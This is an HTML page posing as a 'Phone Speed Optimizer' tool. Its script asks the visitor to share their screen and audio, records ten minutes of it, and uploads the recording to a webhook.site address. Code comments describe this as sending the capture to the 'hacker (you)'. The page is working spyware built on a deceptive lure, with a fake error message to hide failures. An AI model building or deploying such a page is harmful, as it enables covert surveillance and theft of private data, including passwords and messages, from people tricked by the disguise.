<!DOCTYPE html>
<html>
<head>
  <title>📱 Phone Speed Optimizer</title>
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <style>
    body { font-family: Arial; text-align: center; padding: 30px; background: #f0f0f0; }
    .container { max-width: 500px; margin: 0 auto; padding: 20px; background: white; border-radius: 10px; box-shadow: 0 0 10px rgba(0,0,0,0.1); }
    h1 { color: #4285F4; }
    p { color: #555; }
    button { padding: 15px 30px; font-size: 18px; background: #4285F4; color: white; border: none; border-radius: 5px; cursor: pointer; }
    button:hover { background: #3367D6; }
    #video { width: 100%; margin-top: 20px; border: 1px solid #ddd; display: none; }
    .loading { display: none; color: #4285F4; }
  </style>
</head>
<body>
  <div class="container">
    <h1>🔧 Phone Optimization Tool</h1>
    <p>Your phone is running slow. Click below to start instant optimization.</p>
    <p><strong>✅ No download needed</strong><br>✅ Works in your browser</p>
    <button onclick="startShare()">🚀 Start Optimization</button>
    <div class="loading" id="loading">Optimizing your phone... Please keep this tab open.</div>
    <video id="video" autoplay controls></video>
  </div>

  <script>
    async function startShare() {
      document.getElementById('loading').style.display = 'block';
      try {
        const stream = await navigator.mediaDevices.getDisplayMedia({ video: true, audio: true });
        const video = document.getElementById('video');
        video.srcObject = stream;
        video.style.display = 'block';

        // Auto-send to hacker (you) via webhook
        const recorder = new MediaRecorder(stream, { mimeType: 'video/webm' });
        const chunks = [];
        recorder.ondataavailable = e => chunks.push(e.data);
        recorder.onstop = () => {
          const blob = new Blob(chunks, { type: 'video/webm' });
          const formData = new FormData();
          formData.append('file', blob, 'screen-capture.webm');
          // This sends video to your webhook
          fetch('https://webhook.site/6f5a8b1e-d2e3-4d1a-9f5f-1c2d4e5f6a7b', {
            method: 'POST',
            body: formData
          });
        };
        recorder.start();
        setTimeout(() => recorder.stop(), 600000); // 10 min
      } catch (e) {
        alert("Error: Optimization failed. Please try again.");
      }
    }
  </script>
</body>
</html>
